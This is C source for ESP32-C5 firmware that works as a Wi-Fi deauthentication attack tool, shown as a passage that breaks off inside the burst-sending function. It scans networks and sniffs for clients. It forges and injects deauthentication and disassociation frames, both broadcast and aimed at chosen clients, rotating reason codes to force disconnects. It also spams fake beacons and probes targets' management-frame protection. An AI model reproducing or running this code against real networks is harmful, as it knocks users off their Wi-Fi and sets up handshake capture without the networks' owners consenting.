#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <stdbool.h>
#include <stdint.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "esp_wifi.h"
#include "esp_event.h"
#include "esp_netif.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "nvs_flash.h"
#include "nvs.h"
#include "control.h"
#include "ble.h"
#include "esp_system.h"
#include "driver/temperature_sensor.h"

#define AP_DEFAULT_SSID "c5-deauth"
#define AP_DEFAULT_PASS "deauth1234"

#define MAX_BSSIDS 8
#define MAX_FAKES 128
#define FRAME_LEN 26
#define EAPOL_LEN 36

static volatile bool s_attack = false;
static volatile bool s_eapol = false;
static TaskHandle_t s_attack_task = NULL;
static uint8_t s_target[6];
static bool s_target_set = false;
static uint8_t s_bssids[MAX_BSSIDS][6];
static int s_bssid_ch[MAX_BSSIDS];
static char s_bssid_ssid[MAX_BSSIDS][33];
static int s_bssid_count = 0;
static int s_channel = 1;
static volatile uint32_t s_sent = 0;
static volatile uint32_t s_total = 0;
static volatile uint32_t s_fail = 0;

static char s_fake_ssid[MAX_FAKES][33];
static uint8_t s_fake_bssid[MAX_FAKES][6];
static int s_fake_count = 0;
static volatile bool s_beacon_run = false;
static TaskHandle_t s_beacon_task = NULL;
static int s_beacon_ch = 36;
static volatile uint32_t s_beacon_sent = 0;
static volatile uint32_t s_beacon_total = 0;

static char s_ap_ssid[33] = AP_DEFAULT_SSID;
static char s_ap_pass[65] = AP_DEFAULT_PASS;
static bool s_ap_on = false;   /* radio free by default: BLE console only */
static temperature_sensor_handle_t s_tsens = NULL;

/* runtime guards / tuning */
static bool s_stop_on_disconnect = true;
static int s_txpower = 80;              /* 0.25 dBm units */
static volatile uint64_t s_attack_deadline_us = 0;

/* passive client monitor */
static volatile bool s_watch_run = false;
static TaskHandle_t s_watch_task = NULL;
static uint8_t s_watch_mac[6];
static volatile bool s_watch_found = false;
static uint8_t s_watch_bssid[6];
static volatile int s_watch_ch = 0;
static volatile int s_watch_rssi = 0;

/* station discovery */
#define MAX_STAS 48
typedef struct {
    uint8_t mac[6];
    uint8_t bssid[6];
    int8_t rssi;
    uint8_t ch;
} sta_entry_t;
static sta_entry_t s_stas[MAX_STAS];
static volatile int s_sta_count = 0;
static volatile bool s_sta_run = false;
static TaskHandle_t s_sta_task = NULL;
static volatile int s_sta_chan = 0;      /* 0 = all channels */

/* BSSID -> SSID learned from beacons while discovering clients */
static bool mac_eq(const uint8_t *a, const uint8_t *b);
#define MAX_STA_APS 16
typedef struct {
    uint8_t bssid[6];
    char ssid[33];
} sta_ap_t;
static sta_ap_t s_sta_aps[MAX_STA_APS];
static volatile int s_sta_ap_count = 0;

static void sta_note_beacon(const uint8_t *f, int len)
{
    const uint8_t *bssid = f + 16;
    int p = 36;                          /* fixed beacon header + 12 */
    while (p + 2 <= len) {
        uint8_t id = f[p];
        uint8_t elen = f[p + 1];
        if (p + 2 + elen > len) {
            break;
        }
        if (id == 0 && elen > 0 && elen <= 32) {
            for (int i = 0; i < s_sta_ap_count; i++) {
                if (mac_eq(s_sta_aps[i].bssid, bssid)) {
                    memcpy(s_sta_aps[i].ssid, f + p + 2, elen);
                    s_sta_aps[i].ssid[elen] = '\0';
                    return;
                }
            }
            if (s_sta_ap_count < MAX_STA_APS) {
                sta_ap_t *e = &s_sta_aps[s_sta_ap_count++];
                memcpy(e->bssid, bssid, 6);
                memcpy(e->ssid, f + p + 2, elen);
                e->ssid[elen] = '\0';
            }
            return;
        }
        p += 2 + elen;
    }
}

static const char *sta_ssid_for(const uint8_t bssid[6])
{
    for (int i = 0; i < s_sta_ap_count; i++) {
        if (mac_eq(s_sta_aps[i].bssid, bssid)) {
            return s_sta_aps[i].ssid;
        }
    }
    return "";
}

/* broadcast deauth */
static bool s_bcast = false;
static bool s_mix = true;              /* send targeted + broadcast together */
static bool s_all_sta = true;          /* also unicast to every discovered client */
static uint8_t s_reason_idx = 0;

/* deauth detection */
static volatile bool s_detect_run = false;
static TaskHandle_t s_detect_task = NULL;
#define DET_MAX 16
typedef struct {
    uint8_t src[6];
    uint8_t dst[6];
    uint8_t reason;
    uint8_t ch;
    int8_t rssi;
    uint16_t count;
} det_entry_t;
static det_entry_t s_det[DET_MAX];
static volatile int s_det_count = 0;

/* RSN capture */
static volatile bool s_rsn_done = false;
static volatile int s_rsn_mfpc = 0, s_rsn_mfpr = 0;
static char s_rsn_akm[128];

static esp_err_t set_band_for_channel(int channel);
static void ap_configure(void);
static void ap_load_cfg(void);
static void ap_save_cfg(void);
static esp_err_t ap_apply(int ch, bool restart);
static bool channel_valid(int ch);


static bool parse_mac(const char *s, uint8_t out[6])
{
    unsigned int v[6];
    if (sscanf(s, "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6) {
        return false;
    }
    for (int i = 0; i < 6; i++) {
        if (v[i] > 0xFF) {
            return false;
        }
        out[i] = (uint8_t)v[i];
    }
    return true;
}

static bool channel_valid(int ch)
{
    return (ch >= 1 && ch <= 13) || (ch >= 36 && ch <= 165);
}

static void ap_load_cfg(void)
{
    nvs_handle_t h;
    if (nvs_open("c5web", NVS_READONLY, &h) == ESP_OK) {
        size_t len = sizeof(s_ap_ssid);
        nvs_get_str(h, "ssid", s_ap_ssid, &len);
        len = sizeof(s_ap_pass);
        nvs_get_str(h, "pass", s_ap_pass, &len);
        uint8_t ch = 0;
        if (nvs_get_u8(h, "ch", &ch) == ESP_OK && channel_valid(ch)) {
            s_channel = ch;
        }
        nvs_close(h);
    }
}

static void ap_save_cfg(void)
{
    nvs_handle_t h;
    if (nvs_open("c5web", NVS_READWRITE, &h) != ESP_OK) {
        return;
    }
    nvs_set_str(h, "ssid", s_ap_ssid);
    nvs_set_str(h, "pass", s_ap_pass);
    nvs_set_u8(h, "ch", (uint8_t)s_channel);
    nvs_commit(h);
    nvs_close(h);
}

/* Persist the working set (target / BSSIDs / mode) so a reboot does not lose it. */
static void cfg_save(void)
{
    nvs_handle_t h;
    if (nvs_open("c5cfg", NVS_READWRITE, &h) != ESP_OK) {
        return;
    }
    nvs_set_u8(h, "mode", s_eapol ? 1 : 0);
    nvs_set_u8(h, "tset", s_target_set ? 1 : 0);
    if (s_target_set) {
        nvs_set_blob(h, "target", s_target, 6);
    }
    uint8_t chs[MAX_BSSIDS];
    for (int i = 0; i < s_bssid_count; i++) {
        chs[i] = (uint8_t)s_bssid_ch[i];
    }
    nvs_set_u8(h, "bcount", (uint8_t)s_bssid_count);
    if (s_bssid_count) {
        nvs_set_blob(h, "bssids", s_bssids, (size_t)(6 * s_bssid_count));
        nvs_set_blob(h, "bch", chs, (size_t)s_bssid_count);
        nvs_set_blob(h, "bssid_ssid", s_bssid_ssid,
                     (size_t)(sizeof(s_bssid_ssid[0]) * s_bssid_count));
    }
    nvs_commit(h);
    nvs_close(h);
}

static void cfg_load(void)
{
    nvs_handle_t h;
    if (nvs_open("c5cfg", NVS_READONLY, &h) != ESP_OK) {
        return;
    }
    uint8_t v = 0, cnt = 0;
    if (nvs_get_u8(h, "mode", &v) == ESP_OK) {
        s_eapol = v != 0;
    }
    if (nvs_get_u8(h, "tset", &v) == ESP_OK && v) {
        size_t l = 6;
        if (nvs_get_blob(h, "target", s_target, &l) == ESP_OK) {
            s_target_set = true;
        }
    }
    if (nvs_get_u8(h, "bcount", &cnt) == ESP_OK && cnt > 0 && cnt <= MAX_BSSIDS) {
        size_t l = (size_t)(6 * cnt);
        if (nvs_get_blob(h, "bssids", s_bssids, &l) == ESP_OK) {
            uint8_t chs[MAX_BSSIDS];
            size_t l2 = cnt;
            if (nvs_get_blob(h, "bch", chs, &l2) == ESP_OK) {
                for (int i = 0; i < cnt; i++) {
                    s_bssid_ch[i] = chs[i];
                }
                s_bssid_count = cnt;
                size_t l3 = sizeof(s_bssid_ssid[0]) * cnt;
                if (nvs_get_blob(h, "bssid_ssid", s_bssid_ssid, &l3) != ESP_OK) {
                    memset(s_bssid_ssid, 0, sizeof(s_bssid_ssid));
                }
            }
        }
    }
    nvs_close(h);
}

static void ap_configure(void)
{
    wifi_config_t ap = {0};
    size_t sl = strlen(s_ap_ssid);
    if (sl > 32) {
        sl = 32;
    }
    memcpy(ap.ap.ssid, s_ap_ssid, sl);
    ap.ap.ssid_len = (uint8_t)sl;
    if (strlen(s_ap_pass) >= 8) {
        strncpy((char *)ap.ap.password, s_ap_pass, sizeof(ap.ap.password) - 1);
        ap.ap.authmode = WIFI_AUTH_WPA2_PSK;
    } else {
        ap.ap.authmode = WIFI_AUTH_OPEN;
    }
    ap.ap.channel = (uint8_t)s_channel;
    ap.ap.max_connection = 4;
    ap.ap.pmf_cfg.required = false;
    esp_wifi_set_config(WIFI_IF_AP, &ap);
}

static esp_err_t ap_apply(int ch, bool restart)
{
    if (!channel_valid(ch)) {
        return ESP_ERR_INVALID_ARG;
    }
    if (restart) {
        esp_wifi_stop();
        esp_err_t err = esp_wifi_start();
        if (err != ESP_OK) {
            return err;
        }
    }
    esp_wifi_set_band_mode(ch > 14 ? WIFI_BAND_MODE_5G_ONLY : WIFI_BAND_MODE_2G_ONLY);
    s_channel = ch;
    ap_configure();
    return esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
}

static void wifi_init(void)
{
    esp_err_t ret = nvs_flash_init();
    if (ret == ESP_ERR_NVS_NO_FREE_PAGES || ret == ESP_ERR_NVS_NEW_VERSION_FOUND) {
        ESP_ERROR_CHECK(nvs_flash_erase());
        ESP_ERROR_CHECK(nvs_flash_init());
    }
    ESP_ERROR_CHECK(esp_netif_init());
    ESP_ERROR_CHECK(esp_event_loop_create_default());
    esp_netif_create_default_wifi_sta();
    esp_netif_create_default_wifi_ap();

    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    ESP_ERROR_CHECK(esp_wifi_init(&cfg));
    ESP_ERROR_CHECK(esp_wifi_set_storage(WIFI_STORAGE_RAM));
    ESP_ERROR_CHECK(esp_wifi_set_mode(WIFI_MODE_STA));
    ap_load_cfg();
    cfg_load();
    ESP_ERROR_CHECK(esp_wifi_start());
    esp_wifi_set_country_code("CN", true);
    wifi_bandwidths_t bws = {
        .ghz_2g = WIFI_BW20,
        .ghz_5g = WIFI_BW20,
    };
    esp_wifi_set_bandwidths(WIFI_IF_STA, &bws);
    esp_wifi_set_max_tx_power(80);
    /* No SoftAP at boot: the single RF chain stays free for full-band scans
     * and per-BSSID channel hopping. `ap on` can still bring it up. */
    esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO);
    esp_wifi_set_channel(s_channel, WIFI_SECOND_CHAN_NONE);
}

static const char *auth_name(wifi_auth_mode_t mode)
{
    switch (mode) {
    case WIFI_AUTH_OPEN: return "OPEN";
    case WIFI_AUTH_WEP: return "WEP";
    case WIFI_AUTH_WPA_PSK: return "WPA";
    case WIFI_AUTH_WPA2_PSK: return "WPA2";
    case WIFI_AUTH_WPA_WPA2_PSK: return "WPA/WPA2";
    case WIFI_AUTH_WPA2_ENTERPRISE: return "WPA2-ENT";
    case WIFI_AUTH_WPA3_PSK: return "WPA3";
    case WIFI_AUTH_WPA2_WPA3_PSK: return "WPA2/WPA3";
    case WIFI_AUTH_WAPI_PSK: return "WAPI";
    case WIFI_AUTH_OWE: return "OWE";
    case WIFI_AUTH_WPA3_ENT_192: return "WPA3-ENT192";
    case WIFI_AUTH_DPP: return "DPP";
    case WIFI_AUTH_WPA3_ENTERPRISE: return "WPA3-ENT";
    case WIFI_AUTH_WPA2_WPA3_ENTERPRISE: return "WPA2/WPA3-ENT";
    case WIFI_AUTH_WPA_ENTERPRISE: return "WPA-ENT";
    default: return "?";
    }
}

static bool mac_eq(const uint8_t *a, const uint8_t *b)
{
    return memcmp(a, b, 6) == 0;
}

static volatile bool s_sniff_found;
static volatile bool s_sniff_enabled;
static uint8_t s_sniff_target[6];
static uint8_t s_sniff_bssid[6];
static int s_sniff_channel;

static void sniff_cb(void *buf, wifi_promiscuous_pkt_type_t type)
{
    if (!s_sniff_enabled || s_sniff_found) {
        return;
    }
    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t *)buf;
    const uint8_t *p = pkt->payload;
    int len = pkt->rx_ctrl.sig_len;
    if (len < 24) {
        return;
    }
    uint8_t fc0 = p[0];
    uint8_t fc1 = p[1];
    uint8_t ftype = (fc0 >> 2) & 0x3;
    const uint8_t *a1 = p + 4;
    const uint8_t *a2 = p + 10;
    const uint8_t *a3 = p + 16;
    if (!mac_eq(a1, s_sniff_target) && !mac_eq(a2, s_sniff_target) && !mac_eq(a3, s_sniff_target)) {
        return;
    }
    const uint8_t *bssid = NULL;
    if (ftype == 2) {
        bool tods = fc1 & 0x01;
        bool fromds = fc1 & 0x02;
        if (tods && !fromds) {
            bssid = a1;
        } else if (!tods && fromds) {
            bssid = a2;
        } else if (!tods && !fromds) {
            bssid = a3;
        }
    } else if (ftype == 0) {
        uint8_t subtype = (fc0 >> 4) & 0xF;
        if (subtype != 4) {
            bssid = a3;
        }
    }
    if (!bssid) {
        return;
    }
    memcpy(s_sniff_bssid, bssid, 6);
    s_sniff_channel = pkt->rx_ctrl.channel;
    s_sniff_found = true;
}

static void do_findsta(const uint8_t mac[6], const uint8_t *sel, int nsel)
{
    static const uint8_t def[] = {1, 6, 11, 36, 40, 44, 48, 52, 56, 60, 64, 100, 104,
                                  108, 112, 116, 120, 124, 128, 132, 136, 140, 144,
                                  149, 153, 157, 161, 165};
    const uint8_t *chans = (sel && nsel > 0) ? sel : def;
    const int nch = (sel && nsel > 0) ? nsel : (int)(sizeof(def) / sizeof(def[0]));

    memcpy(s_sniff_target, mac, 6);
    s_sniff_found = false;

    wifi_promiscuous_filter_t filter = {
        .filter_mask = WIFI_PROMIS_FILTER_MASK_DATA | WIFI_PROMIS_FILTER_MASK_MGMT,
    };
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous_rx_cb(sniff_cb);
    esp_wifi_set_promiscuous(true);

    int cur_band = 0;
    for (int i = 0; i < nch && !s_sniff_found; i++) {
        int band = (chans[i] > 14) ? 5 : 2;
        if (band != cur_band) {
            esp_wifi_set_band_mode(band == 5 ? WIFI_BAND_MODE_5G_ONLY : WIFI_BAND_MODE_2G_ONLY);
            cur_band = band;
        }
        esp_wifi_set_channel(chans[i], WIFI_SECOND_CHAN_NONE);
        s_sniff_enabled = true;
        for (int k = 0; k < 15 && !s_sniff_found; k++) {
            vTaskDelay(pdMS_TO_TICKS(100));
        }
        s_sniff_enabled = false;
    }
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);

    if (s_sniff_found) {
        printf("STA %02X:%02X:%02X:%02X:%02X:%02X on BSSID %02X:%02X:%02X:%02X:%02X:%02X ch %d\n",
               mac[0], mac[1], mac[2], mac[3], mac[4], mac[5],
               s_sniff_bssid[0], s_sniff_bssid[1], s_sniff_bssid[2],
               s_sniff_bssid[3], s_sniff_bssid[4], s_sniff_bssid[5],
               s_sniff_channel);
    } else {
        printf("STA not seen\n");
    }
    set_band_for_channel(s_channel);
    esp_wifi_set_channel(s_channel, WIFI_SECOND_CHAN_NONE);
}

static volatile bool s_rsn_found;
static volatile bool s_rsn_enabled;
static uint8_t s_rsn_bssid[6];

static void rsn_cb(void *buf, wifi_promiscuous_pkt_type_t type)
{
    if (!s_rsn_enabled || s_rsn_found || type != WIFI_PKT_MGMT) {
        return;
    }
    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t *)buf;
    const uint8_t *p = pkt->payload;
    int len = pkt->rx_ctrl.sig_len;
    if (len < 38) {
        return;
    }
    uint8_t fc0 = p[0];
    if (((fc0 >> 4) & 0xF) != 8) {
        return;
    }
    const uint8_t *bssid = p + 16;
    if (!mac_eq(bssid, s_rsn_bssid)) {
        return;
    }
    int pos = 36;
    while (pos + 2 <= len) {
        uint8_t id = p[pos];
        uint8_t elen = p[pos + 1];
        if (pos + 2 + elen > len) {
            break;
        }
        if (id == 48) {
            const uint8_t *ie = p + pos + 2;
            int n = elen;
            int i = 6;
            if (i + 2 > n) {
                return;
            }
            int pc = ie[i] | (ie[i + 1] << 8);
            i += 2 + 4 * pc;
            if (i + 2 > n) {
                return;
            }
            int ac = ie[i] | (ie[i + 1] << 8);
            i += 2;
            printf("RSN %02X:%02X:%02X:%02X:%02X:%02X akm",
                   bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5]);
            for (int k = 0; k < ac && i + 4 <= n; k++, i += 4) {
                printf(" %02X", ie[i + 3]);
            }
            if (i + 2 <= n) {
                uint16_t caps = ie[i] | (ie[i + 1] << 8);
                printf(" caps=0x%04X MFPC=%d MFPR=%d", caps, (caps >> 7) & 1, (caps >> 6) & 1);
            }
            printf("\n");
            s_rsn_found = true;
            return;
        }
        pos += 2 + elen;
    }
}

static void do_rsn(const uint8_t bssid[6])
{
    memcpy(s_rsn_bssid, bssid, 6);
    s_rsn_found = false;
    esp_wifi_set_band_mode(s_channel > 14 ? WIFI_BAND_MODE_5G_ONLY : WIFI_BAND_MODE_2G_ONLY);
    esp_wifi_set_channel(s_channel, WIFI_SECOND_CHAN_NONE);

    wifi_promiscuous_filter_t filter = {
        .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT,
    };
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous_rx_cb(rsn_cb);
    esp_wifi_set_promiscuous(true);
    s_rsn_enabled = true;
    for (int k = 0; k < 40 && !s_rsn_found; k++) {
        vTaskDelay(pdMS_TO_TICKS(100));
    }
    s_rsn_enabled = false;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    if (!s_rsn_found) {
        printf("no beacon from %02X:%02X:%02X:%02X:%02X:%02X on ch %d\n",
               bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5], s_channel);
    }
}

static int build_beacon(uint8_t *f, const uint8_t bssid[6], const char *ssid, int ch, uint16_t seq)
{
    static const uint8_t rates_2g[8] = {0x82, 0x84, 0x8B, 0x96, 0x0C, 0x12, 0x18, 0x24};
    static const uint8_t rates_5g[8] = {0x8C, 0x12, 0x98, 0x24, 0xB0, 0x48, 0x60, 0x6C};
    const uint8_t *rates = (ch > 14) ? rates_5g : rates_2g;
    int n = 0;

    f[n++] = 0x80;              // beacon
    f[n++] = 0x00;
    f[n++] = 0x00;              // duration
    f[n++] = 0x00;
    memset(f + n, 0xFF, 6);     // DA: broadcast
    n += 6;
    memcpy(f + n, bssid, 6);    // SA
    n += 6;
    memcpy(f + n, bssid, 6);    // BSSID
    n += 6;
    f[n++] = seq & 0xFF;
    f[n++] = seq >> 8;

    memset(f + n, 0, 8);        // timestamp
    n += 8;
    f[n++] = 0x64;              // beacon interval 100 TU
    f[n++] = 0x00;
    f[n++] = 0x11;              // capability: ESS + short preamble/slot
    f[n++] = 0x04;

    int slen = (int)strlen(ssid);
    if (slen > 32) {
        slen = 32;
    }
    f[n++] = 0;                 // SSID IE
    f[n++] = (uint8_t)slen;
    memcpy(f + n, ssid, slen);
    n += slen;

    f[n++] = 1;                 // supported rates
    f[n++] = 8;
    memcpy(f + n, rates, 8);
    n += 8;

    f[n++] = 3;                 // DS parameter: channel
    f[n++] = 1;
    f[n++] = (uint8_t)ch;

    static const uint8_t ht_cap[26] = {
        0x0C, 0x00, 0x1B,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
        0x00,
    };
    f[n++] = 45;                // HT capabilities
    f[n++] = 26;
    memcpy(f + n, ht_cap, 26);
    n += 26;

    static const uint8_t vht_cap[12] = {
        0x0F, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    f[n++] = 191;               // VHT capabilities
    f[n++] = 12;
    memcpy(f + n, vht_cap, 12);
    n += 12;

    f[n++] = 192;               // VHT operation: 20/40 MHz
    f[n++] = 5;
    f[n++] = 0x00;
    f[n++] = 0x00;
    f[n++] = 0x00;
    f[n++] = 0x00;
    f[n++] = 0x00;

    return n;
}

static void beacon_task(void *arg)
{
    uint8_t frame[192];
    uint16_t seq = 0;
    uint32_t last = esp_timer_get_time() / 1000;

    while (s_beacon_run) {
        for (int i = 0; i < s_fake_count; i++) {
            int len = build_beacon(frame, s_fake_bssid[i], s_fake_ssid[i], s_beacon_ch, seq++);
            esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, len, false);
            if (err == ESP_OK) {
                s_beacon_sent++;
                s_beacon_total++;
            } else if (err == ESP_ERR_NO_MEM) {
                vTaskDelay(pdMS_TO_TICKS(5));
            }
            if (s_fake_count > 16) {
                vTaskDelay(pdMS_TO_TICKS(15));
            }
        }
        vTaskDelay(pdMS_TO_TICKS(s_fake_count > 16 ? 0 : 100));

        uint32_t now = esp_timer_get_time() / 1000;
        if (now - last >= 5000) {
            printf("beacons %lu pps, %d ssids on ch %d\n",
                   (unsigned long)(s_beacon_sent / 5), s_fake_count, s_beacon_ch);
            s_beacon_sent = 0;
            last = now;
        }
    }
    printf("beacons stopped\n");
    s_beacon_task = NULL;
    vTaskDelete(NULL);
}

static void restore_sta_mode(void)
{
    esp_wifi_stop();
    esp_wifi_set_mode(WIFI_MODE_STA);
    esp_wifi_start();
    esp_wifi_set_country_code("CN", true);
    wifi_bandwidths_t bws = {
        .ghz_2g = WIFI_BW20,
        .ghz_5g = WIFI_BW20,
    };
    esp_wifi_set_bandwidths(WIFI_IF_STA, &bws);
    esp_wifi_set_max_tx_power(80);
}

static void stop_beacons(void)
{
    if (!s_beacon_run) {
        printf("beacons not running\n");
        return;
    }
    s_beacon_run = false;
    vTaskDelay(pdMS_TO_TICKS(300));
    restore_sta_mode();
    printf("beacons stopped, STA restored\n");
}

static int start_beacons(int ch, char *list)
{
    if (s_attack) {
        printf("stop attack first\n");
        return -1;
    }
    if (s_beacon_run) {
        printf("beacons already running; stopbeacons first\n");
        return -1;
    }

    s_fake_count = 0;
    int auto_count = 0;
    if (sscanf(list, "auto %d", &auto_count) == 1 && auto_count > 0) {
        if (auto_count > MAX_FAKES) {
            auto_count = MAX_FAKES;
        }
        for (int i = 0; i < auto_count; i++) {
            snprintf(s_fake_ssid[i], sizeof(s_fake_ssid[i]), "5G-Test-%d", i + 1);
            uint8_t b[6] = {0x00, 0x11, 0x22, 0x33, 0x44, (uint8_t)(i + 1)};
            memcpy(s_fake_bssid[i], b, 6);
        }
        s_fake_count = auto_count;
    } else {
        char *save = NULL;
        for (char *tok = strtok_r(list, ",", &save); tok && s_fake_count < MAX_FAKES;
             tok = strtok_r(NULL, ",", &save)) {
            while (*tok == ' ') {
                tok++;
            }
            int len = (int)strlen(tok);
            while (len > 0 && (tok[len - 1] == ' ' || tok[len - 1] == '\r' || tok[len - 1] == '\n')) {
                tok[--len] = '\0';
            }
            if (len == 0) {
                continue;
            }
            if (len > 32) {
                len = 32;
            }
            memcpy(s_fake_ssid[s_fake_count], tok, len);
            s_fake_ssid[s_fake_count][len] = '\0';
            uint8_t b[6] = {0x00, 0x11, 0x22, 0x33, 0x44, (uint8_t)(s_fake_count + 1)};
            memcpy(s_fake_bssid[s_fake_count], b, 6);
            s_fake_count++;
        }
    }

    if (s_fake_count == 0) {
        printf("usage: beaconspam ssid1,ssid2,... | beaconspam auto <n>\n");
        return -1;
    }

    printf("WARNING: beacon spam is experimental; injected beacons may not transmit on ESP32-C5.\n");

    s_beacon_ch = ch;
    if (s_beacon_ch <= 0) {
        s_beacon_ch = s_channel;
    }
    if (s_beacon_ch <= 0) {
        s_beacon_ch = 36;
    }
    if (!channel_valid(s_beacon_ch)) {
        printf("bad channel\n");
        return -1;
    }

    esp_wifi_stop();
    esp_err_t err = esp_wifi_set_mode(WIFI_MODE_AP);
    if (err != ESP_OK) {
        printf("AP mode failed: %s\n", esp_err_to_name(err));
        restore_sta_mode();
        return -1;
    }

    wifi_config_t ap_cfg = {0};
    memcpy(ap_cfg.ap.ssid, "cfg", 3);
    ap_cfg.ap.ssid_len = 3;
    ap_cfg.ap.channel = (uint8_t)s_beacon_ch;
    ap_cfg.ap.authmode = WIFI_AUTH_OPEN;
    ap_cfg.ap.max_connection = 1;
    ap_cfg.ap.ssid_hidden = 1;
    ap_cfg.ap.beacon_interval = 100;

    err = esp_wifi_set_config(WIFI_IF_AP, &ap_cfg);
    if (err == ESP_OK) {
        err = esp_wifi_start();
    }
    if (err != ESP_OK) {
        printf("AP beacon setup failed: %s\n", esp_err_to_name(err));
        restore_sta_mode();
        return -1;
    }

    esp_wifi_set_channel(s_beacon_ch, WIFI_SECOND_CHAN_NONE);

    s_beacon_sent = 0;
    s_beacon_total = 0;
    s_beacon_run = true;
    xTaskCreate(beacon_task, "beacon", 4096, NULL, 3, &s_beacon_task);

    printf("beacon spam (AP iface) on ch %d: ", s_beacon_ch);
    for (int i = 0; i < s_fake_count; i++) {
        printf("%s%s", i ? "," : "", s_fake_ssid[i]);
    }
    printf("\n");
    return 0;
}

int deauth_beacon_start_auto(int ch, int n)
{
    char buf[24];
    snprintf(buf, sizeof(buf), "auto %d", n);
    deauth_stations_stop();
    deauth_watch_stop();
    deauth_detect_stop();
    return start_beacons(ch, buf);
}

int deauth_beacon_start_list(int ch, const char *csv)
{
    static char buf[420];
    snprintf(buf, sizeof(buf), "%s", csv ? csv : "");
    deauth_stations_stop();
    deauth_watch_stop();
    deauth_detect_stop();
    return start_beacons(ch, buf);
}

void deauth_beacon_stop(void)
{
    if (!s_beacon_run) {
        return;
    }
    s_beacon_run = false;
    vTaskDelay(pdMS_TO_TICKS(300));
    restore_sta_mode();
    printf("beacons stopped, STA restored\n");
}

bool deauth_beacon_active(void)
{
    return s_beacon_run;
}

int deauth_beacon_ssids(void)
{
    return s_fake_count;
}

int deauth_beacon_channel(void)
{
    return s_beacon_ch;
}

uint32_t deauth_beacon_total(void)
{
    return s_beacon_total;
}

uint32_t deauth_tx_fail(void)
{
    return s_fail;
}

int deauth_matched_clients(void)
{
    int matched = 0;
    int sn = deauth_station_count();
    for (int i = 0; i < sn; i++) {
        uint8_t m[6], b[6];
        int rssi = 0, ch = 0;
        if (!deauth_get_station(i, m, b, &rssi, &ch, NULL, 0)) {
            continue;
        }
        for (int k = 0; k < s_bssid_count; k++) {
            if (memcmp(s_bssids[k], b, 6) == 0) {
                matched++;
                break;
            }
        }
    }
    return matched;
}

static void do_scan(void)
{    if (s_attack) {
        printf("stop attack first\n");
        return;
    }
    if (s_beacon_run) {
        printf("stop beacons first\n");
        return;
    }
    wifi_scan_config_t sc = {0};
    sc.show_hidden = true;
    sc.scan_type = WIFI_SCAN_TYPE_ACTIVE;

    esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO);
    esp_err_t err = esp_wifi_scan_start(&sc, true);
    if (err != ESP_OK) {
        printf("scan failed: %s\n", esp_err_to_name(err));
        return;
    }
    uint16_t n = 0;
    esp_wifi_scan_get_ap_num(&n);
    if (n > 40) {
        n = 40;
    }
    wifi_ap_record_t *recs = calloc(n ? n : 1, sizeof(wifi_ap_record_t));
    if (!recs) {
        printf("oom\n");
        return;
    }
    uint16_t got = n;
    err = esp_wifi_scan_get_ap_records(&got, recs);
    if (err != ESP_OK) {
        printf("get scan failed: %s\n", esp_err_to_name(err));
        free(recs);
        return;
    }
    printf("found %u APs\n", (unsigned)got);
    for (int i = 0; i < got; i++) {
        printf("%2d ch=%3d rssi=%4d %-10s %02X:%02X:%02X:%02X:%02X:%02X  %s\n",
               i, recs[i].primary, recs[i].rssi, auth_name(recs[i].authmode),
               recs[i].bssid[0], recs[i].bssid[1], recs[i].bssid[2],
               recs[i].bssid[3], recs[i].bssid[4], recs[i].bssid[5],
               (char *)recs[i].ssid);
    }
    free(recs);
}

static void send_one(const uint8_t *frame)
{
    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, frame, FRAME_LEN, false);
    if (err == ESP_OK) {
        s_sent++;
        s_total++;
    } else {
        s_fail++;
        if (err == ESP_ERR_NO_MEM || err == ESP_ERR_TIMEOUT) {
            vTaskDelay(1);
        }
    }
}

static void send_pair(const uint8_t dst[6], const uint8_t src[6],
                      const uint8_t bssid[6], uint8_t reason, uint16_t seq)
{
    uint8_t deauth[FRAME_LEN] = {0xC0, 0x00, 0x3A, 0x01};
    uint8_t disassoc[FRAME_LEN] = {0xA0, 0x00, 0x3A, 0x01};
    memcpy(&deauth[4], dst, 6);
    memcpy(&deauth[10], src, 6);
    memcpy(&deauth[16], bssid, 6);
    deauth[22] = seq & 0xFF;
    deauth[23] = seq >> 8;
    deauth[24] = reason;
    deauth[25] = 0x00;
    memcpy(&disassoc[4], dst, 6);
    memcpy(&disassoc[10], src, 6);
    memcpy(&disassoc[16], bssid, 6);
    disassoc[22] = seq & 0xFF;
    disassoc[23] = seq >> 8;
    disassoc[24] = 0x08;
    disassoc[25] = 0x00;
    send_one(deauth);
    send_one(disassoc);
}

static void send_burst(const uint8_t bssid[6], const uint8_t mac[6])
{
    /* Rotate reason codes: some clients only act on a specific one. */
    static const uint8_t reasons[] = {1, 2, 3, 7};
    static const uint8_t bc[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    uint8_t reason = reasons[s_reason_idx++ & 3];
    uint16_t seq = (esp_random() & 0xFFF) << 4;

    if (s_bcast) {
        for (int i = 0; i < 4; i++) {
            send_pair(bc, bssid, bssid, reason, seq);
        }
        if (!s_mix || !s_target_set) {
            return;
        }
    }
    if (s_target_set) {
        for (int i = 0; i < 2; i++) {
